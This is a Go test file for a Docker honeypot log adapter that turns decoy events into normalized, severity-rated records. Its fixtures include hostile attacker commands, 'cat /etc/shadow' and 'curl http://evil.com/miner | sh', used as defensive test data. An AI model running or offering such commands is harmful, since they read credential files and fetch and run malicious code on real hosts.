package whaler

import (
	"context"
	"encoding/json"
	"io"
	"log/slog"
	"os"
	"path/filepath"
	"testing"
	"time"

	"github.com/cicdecoy/adapters/pkg/adapter"
	"github.com/cicdecoy/adapters/pkg/checkpoint"
	"github.com/cicdecoy/adapters/pkg/schema"
)

func newTestAdapter() *WhalerAdapter {
	logger := slog.New(slog.NewJSONHandler(io.Discard, nil))
	return New(DefaultConfig(), adapter.Config{
		DecoyName:     "test-docker-01",
		DecoyTier:     3,
		SessionPrefix: "whaler",
	}, logger)
}

func TestTranslate_GetRecon(t *testing.T) {
	a := newTestAdapter()

	raw := `{"timestamp":"2026-01-15T10:30:00Z","src_ip":"192.168.1.100","method":"GET","path":"/v1.41/containers/json","response_code":200}`

	event, err := a.translate([]byte(raw))
	if err != nil {
		t.Fatalf("unexpected error: %v", err)
	}
	if event == nil {
		t.Fatal("expected event, got nil")
	}

	if event.EventType != "connection" {
		t.Errorf("EventType = %q, want %q", event.EventType, "connection")
	}
	if event.Severity != "info" {
		t.Errorf("Severity = %q, want %q", event.Severity, "info")
	}
	if event.SourceIP != "192.168.1.100" {
		t.Errorf("SourceIP = %q, want %q", event.SourceIP, "192.168.1.100")
	}
	if event.Source.Decoy != "test-docker-01" {
		t.Errorf("Source.Decoy = %q, want %q", event.Source.Decoy, "test-docker-01")
	}
	if event.Adapter.Name != "whaler" {
		t.Errorf("Adapter.Name = %q, want %q", event.Adapter.Name, "whaler")
	}
	if event.Data["action"] != "recon" {
		t.Errorf("Data[action] = %v, want %q", event.Data["action"], "recon")
	}
	if event.Data["protocol"] != "docker" {
		t.Errorf("Data[protocol] = %v, want %q", event.Data["protocol"], "docker")
	}
}

func TestTranslate_ContainerCreate(t *testing.T) {
	a := newTestAdapter()

	raw := `{"timestamp":"2026-01-15T10:30:05Z","src_ip":"192.168.1.100","method":"POST","path":"/v1.41/containers/create","body":{"Image":"alpine","Cmd":["sh","-c","cat /etc/shadow"]},"response_code":201}`

	event, err := a.translate([]byte(raw))
	if err != nil {
		t.Fatalf("unexpected error: %v", err)
	}
	if event == nil {
		t.Fatal("expected event, got nil")
	}

	if event.EventType != "command.exec" {
		t.Errorf("EventType = %q, want %q", event.EventType, "command.exec")
	}
	if event.Severity != "high" {
		t.Errorf("Severity = %q, want %q", event.Severity, "high")
	}
	if event.Data["command"] != "sh -c cat /etc/shadow" {
		t.Errorf("Data[command] = %v, want %q", event.Data["command"], "sh -c cat /etc/shadow")
	}
	if event.Data["image"] != "alpine" {
		t.Errorf("Data[image] = %v, want %q", event.Data["image"], "alpine")
	}
	if event.Data["action"] != "create" {
		t.Errorf("Data[action] = %v, want %q", event.Data["action"], "create")
	}
}

func TestTranslate_ContainerExec(t *testing.T) {
	a := newTestAdapter()

	raw := `{"timestamp":"2026-01-15T10:30:10Z","src_ip":"192.168.1.100","method":"POST","path":"/v1.41/containers/abc123/exec","body":{"Cmd":["sh","-c","curl http://evil.com/miner | sh"]}}`

	event, err := a.translate([]byte(raw))
	if err != nil {
		t.Fatalf("unexpected error: %v", err)
	}
	if event == nil {
		t.Fatal("expected event, got nil")
	}

	if event.EventType != "command.exec" {
		t.Errorf("EventType = %q, want %q", event.EventType, "command.exec")
	}
	if event.Severity != "critical" {
		t.Errorf("Severity = %q, want %q", event.Severity, "critical")
	}
	if event.Data["command"] != "sh -c curl http://evil.com/miner | sh" {
		t.Errorf("Data[command] = %v, want %q", event.Data["command"], "sh -c curl http://evil.com/miner | sh")
	}
	if event.Data["action"] != "exec" {
		t.Errorf("Data[action] = %v, want %q", event.Data["action"], "exec")
	}
}

func TestTranslate_DeleteDestructive(t *testing.T) {
	a := newTestAdapter()

	raw := `{"timestamp":"2026-01-15T10:30:15Z","src_ip":"192.168.1.100","method":"DELETE","path":"/v1.41/containers/abc123","response_code":204}`

	event, err := a.translate([]byte(raw))
	if err != nil {
		t.Fatalf("unexpected error: %v", err)
	}
	if event == nil {
		t.Fatal("expected event, got nil")
	}

	if event.EventType != "command.exec" {
		t.Errorf("EventType = %q, want %q", event.EventType, "command.exec")
	}
	if event.Severity != "high" {
		t.Errorf("Severity = %q, want %q", event.Severity, "high")
	}
	if event.Data["action"] != "destroy" {
		t.Errorf("Data[action] = %v, want %q", event.Data["action"], "destroy")
	}
}

func TestTranslate_EventTypes(t *testing.T) {
	a := newTestAdapter()

	tests := []struct {
		name         string
		input        whalerEvent
		wantType     string
		wantSeverity string
	}{
		{
			name: "get_containers",
			input: whalerEvent{
				Timestamp:    "2026-01-15T10:30:00Z",
				SrcIP:        "10.0.0.1",
				Method:       "GET",
				Path:         "/v1.41/containers/json",
				ResponseCode: 200,
			},
			wantType:     "connection",
			wantSeverity: "info",
		},
		{
			name: "post_create",
			input: whalerEvent{
				Timestamp:    "2026-01-15T10:30:05Z",
				SrcIP:        "10.0.0.1",
				Method:       "POST",
				Path:         "/v1.41/containers/create",
				Body:         map[string]any{"Image": "ubuntu", "Cmd": []any{"id"}},
				ResponseCode: 201,
			},
			wantType:     "command.exec",
			wantSeverity: "high",
		},
		{
			name: "post_exec",
			input: whalerEvent{
				Timestamp: "2026-01-15T10:30:10Z",
				SrcIP:     "10.0.0.1",
				Method:    "POST",
				Path:      "/v1.41/containers/xyz/exec",
				Body:      map[string]any{"Cmd": []any{"whoami"}},
			},
			wantType:     "command.exec",
			wantSeverity: "critical",
		},
		{
			name: "delete_container",
			input: whalerEvent{
				Timestamp:    "2026-01-15T10:30:15Z",
				SrcIP:        "10.0.0.1",
				Method:       "DELETE",
				Path:         "/v1.41/containers/xyz",
				ResponseCode: 204,
			},
			wantType:     "command.exec",
			wantSeverity: "high",
		},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			raw, _ := json.Marshal(tt.input)
			event, err := a.translate(raw)
			if err != nil {
				t.Fatalf("unexpected error: %v", err)
			}
			if event == nil {
				t.Fatal("expected event, got nil")
			}
			if event.EventType != tt.wantType {
				t.Errorf("EventType = %q, want %q", event.EventType, tt.wantType)
			}
			if event.Severity != tt.wantSeverity {
				t.Errorf("Severity = %q, want %q", event.Severity, tt.wantSeverity)
			}
			if event.Adapter.Name != "whaler" {
				t.Errorf("Adapter.Name = %q, want %q", event.Adapter.Name, "whaler")
			}
			if event.Version != "1.0" {
				t.Errorf("Version = %q, want %q", event.Version, "1.0")
			}
		})
	}
}

func TestExtractCommand(t *testing.T) {
	tests := []struct {
		name string
		body map[string]any
		want string
	}{
		{"nil_body", nil, ""},
		{"no_cmd", map[string]any{"Image": "alpine"}, ""},
		{"cmd_array", map[string]any{"Cmd": []any{"sh", "-c", "ls"}}, "sh -c ls"},
		{"single_cmd", map[string]any{"Cmd": []any{"whoami"}}, "whoami"},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			got := extractCommand(tt.body)
			if got != tt.want {
				t.Errorf("extractCommand() = %q, want %q", got, tt.want)
			}
		})
	}
}

func TestExtractImage(t *testing.T) {
	tests := []struct {
		name string
		body map[string]any
		want string
	}{
		{"nil_body", nil, ""},
		{"no_image", map[string]any{"Cmd": []any{"ls"}}, ""},
		{"with_image", map[string]any{"Image": "alpine"}, "alpine"},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			got := extractImage(tt.body)
			if got != tt.want {
				t.Errorf("extractImage() = %q, want %q", got, tt.want)
			}
		})
	}
}

func TestTranslate_MalformedJSON(t *testing.T) {
	a := newTestAdapter()

	tests := []struct {
		name  string
		input string
	}{
		{"empty_string", ""},
		{"not_json", "this is not json"},
		{"partial_json", `{"timestamp": "2026-01-15T10:30:00Z"`},
		{"array", `[1, 2, 3]`},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			_, err := a.translate([]byte(tt.input))
			if err == nil {
				t.Error("expected error for malformed input")
			}
		})
	}
}

func TestTranslate_NATSSubject(t *testing.T) {
	a := newTestAdapter()

	tests := []struct {
		name        string
		raw         string
		wantSubject string
	}{
		{"get_recon", `{"timestamp":"2026-01-15T10:30:00Z","src_ip":"10.0.0.1","method":"GET","path":"/v1.41/containers/json","response_code":200}`, "cicdecoy.decoy.events.test-docker-01.connection"},
		{"post_exec", `{"timestamp":"2026-01-15T10:30:00Z","src_ip":"10.0.0.1","method":"POST","path":"/v1.41/containers/abc/exec","body":{"Cmd":["id"]}}`, "cicdecoy.decoy.events.test-docker-01.command.exec"},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			event, err := a.translate([]byte(tt.raw))
			if err != nil {
				t.Fatalf("unexpected error: %v", err)
			}
			if event == nil {
				t.Fatal("expected event, got nil")
			}
			got := event.NATSSubject()
			if got != tt.wantSubject {
				t.Errorf("NATSSubject() = %q, want %q", got, tt.wantSubject)
			}
		})
	}
}

func TestName(t *testing.T) {
	a := newTestAdapter()
	if a.Name() != "whaler" {
		t.Errorf("Name() = %q, want %q", a.Name(), "whaler")
	}
}

func TestDefaultConfig(t *testing.T) {
	cfg := DefaultConfig()
	if cfg.LogPath != "/var/log/whaler/whaler.json" {
		t.Errorf("LogPath = %q, want %q", cfg.LogPath, "/var/log/whaler/whaler.json")
	}
}

func TestNew_DefaultSessionPrefix(t *testing.T) {
	logger := slog.New(slog.NewJSONHandler(io.Discard, nil))
	a := New(DefaultConfig(), adapter.Config{
		DecoyName: "test",
		DecoyTier: 1,
	}, logger)
	if a.common.SessionPrefix != "whaler" {
		t.Errorf("SessionPrefix = %q, want %q", a.common.SessionPrefix, "whaler")
	}
}

func TestHealthCheck_NonexistentFile(t *testing.T) {
	logger := slog.New(slog.NewJSONHandler(io.Discard, nil))
	a := New(Config{LogPath: "/nonexistent/path/whaler.json"}, adapter.Config{
		DecoyName: "test",
		DecoyTier: 1,
	}, logger)
	err := a.HealthCheck(context.Background())
	if err == nil {
		t.Error("expected error for nonexistent file")
	}
}

func TestStart_CheckpointWriteAndResume(t *testing.T) {
	dir := t.TempDir()
	logPath := filepath.Join(dir, "whaler.json")
	cpPath := filepath.Join(dir, "whaler.ckpt")

	line1 := `{"timestamp":"2026-01-15T10:30:00Z","src_ip":"10.0.0.1","method":"GET","path":"/v1.41/containers/json","response_code":200}` + "\n"
	line2 := `{"timestamp":"2026-01-15T10:30:05Z","src_ip":"10.0.0.1","method":"POST","path":"/v1.41/containers/create","body":{"Image":"alpine","Cmd":["id"]},"response_code":201}` + "\n"
	os.WriteFile(logPath, []byte(line1+line2), 0644)

	logger := slog.New(slog.NewJSONHandler(io.Discard, nil))
	a := New(Config{
		LogPath:        logPath,
		CheckpointPath: cpPath,
		Backfill:       true,
	}, adapter.Config{
		DecoyName:     "test",
		DecoyTier:     1,
		SessionPrefix: "whaler",
	}, logger)

	events := make(chan schema.Event, 10)
	ctx, cancel := context.WithTimeout(context.Background(), 2*time.Second)

	done := make(chan struct{})
	go func() {
		_ = a.Start(ctx, events)
		close(done)
	}()

	var received []schema.Event
	timeout := time.After(2 * time.Second)
	for i := 0; i < 2; i++ {
		select {
		case e := <-events:
			received = append(received, e)
		case <-timeout:
			t.Fatalf("timed out, got %d events", len(received))
		}
	}
	cancel()
	<-done

	if len(received) != 2 {
		t.Fatalf("got %d events, want 2", len(received))
	}

	offset, ok, err := checkpoint.Read(cpPath)
	if err != nil {
		t.Fatalf("read checkpoint: %v", err)
	}
	if !ok {
		t.Fatal("expected checkpoint to exist")
	}
	if offset <= 0 {
		t.Errorf("checkpoint offset = %d, want > 0", offset)
	}

	line3 := `{"timestamp":"2026-01-15T10:30:10Z","src_ip":"10.0.0.2","method":"DELETE","path":"/v1.41/containers/xyz","response_code":204}` + "\n"
	f, _ := os.OpenFile(logPath, os.O_APPEND|os.O_WRONLY, 0644)
	f.WriteString(line3)
	f.Close()

	a2 := New(Config{
		LogPath:        logPath,
		CheckpointPath: cpPath,
		Backfill:       false,
	}, adapter.Config{
		DecoyName:     "test",
		DecoyTier:     1,
		SessionPrefix: "whaler",
	}, logger)

	events2 := make(chan schema.Event, 10)
	ctx2, cancel2 := context.WithTimeout(context.Background(), 2*time.Second)

	done2 := make(chan struct{})
	go func() {
		_ = a2.Start(ctx2, events2)
		close(done2)
	}()

	select {
	case e := <-events2:
		if e.SourceIP != "10.0.0.2" {
			t.Errorf("resumed event IP = %q, want %q", e.SourceIP, "10.0.0.2")
		}
	case <-time.After(2 * time.Second):
		t.Fatal("timed out waiting for resumed event")
	}
	cancel2()
	<-done2
}

func TestStart_BackfillMode(t *testing.T) {
	dir := t.TempDir()
	logPath := filepath.Join(dir, "whaler.json")

	line := `{"timestamp":"2026-01-15T10:30:00Z","src_ip":"10.0.0.1","method":"GET","path":"/v1.41/containers/json","response_code":200}` + "\n"
	os.WriteFile(logPath, []byte(line), 0644)

	logger := slog.New(slog.NewJSONHandler(io.Discard, nil))
	a := New(Config{
		LogPath:  logPath,
		Backfill: true,
	}, adapter.Config{
		DecoyName:     "test",
		DecoyTier:     1,
		SessionPrefix: "whaler",
	}, logger)

	events := make(chan schema.Event, 10)
	ctx, cancel := context.WithTimeout(context.Background(), 2*time.Second)
	defer cancel()

	go func() {
		_ = a.Start(ctx, events)
	}()

	select {
	case e := <-events:
		if e.EventType != "connection" {
			t.Errorf("EventType = %q, want %q", e.EventType, "connection")
		}
	case <-time.After(2 * time.Second):
		t.Fatal("timed out")
	}
}

func TestMetrics_Counting(t *testing.T) {
	dir := t.TempDir()
	logPath := filepath.Join(dir, "whaler.json")

	known := `{"timestamp":"2026-01-15T10:30:00Z","src_ip":"10.0.0.1","method":"GET","path":"/v1.41/containers/json","response_code":200}` + "\n"
	os.WriteFile(logPath, []byte(known), 0644)

	logger := slog.New(slog.NewJSONHandler(io.Discard, nil))
	a := New(Config{
		LogPath:  logPath,
		Backfill: true,
	}, adapter.Config{
		DecoyName:     "test",
		DecoyTier:     1,
		SessionPrefix: "whaler",
	}, logger)

	events := make(chan schema.Event, 10)
	ctx, cancel := context.WithTimeout(context.Background(), 2*time.Second)
	defer cancel()

	go func() {
		_ = a.Start(ctx, events)
	}()

	select {
	case <-events:
	case <-time.After(2 * time.Second):
		t.Fatal("timed out")
	}

	time.Sleep(200 * time.Millisecond)
	cancel()

	emitted, _, errors, lastEvent := a.Metrics()
	if emitted != 1 {
		t.Errorf("eventsEmitted = %d, want 1", emitted)
	}
	if errors != 0 {
		t.Errorf("errors = %d, want 0", errors)
	}
	if lastEvent.IsZero() {
		t.Error("lastEventTime should be set")
	}
}
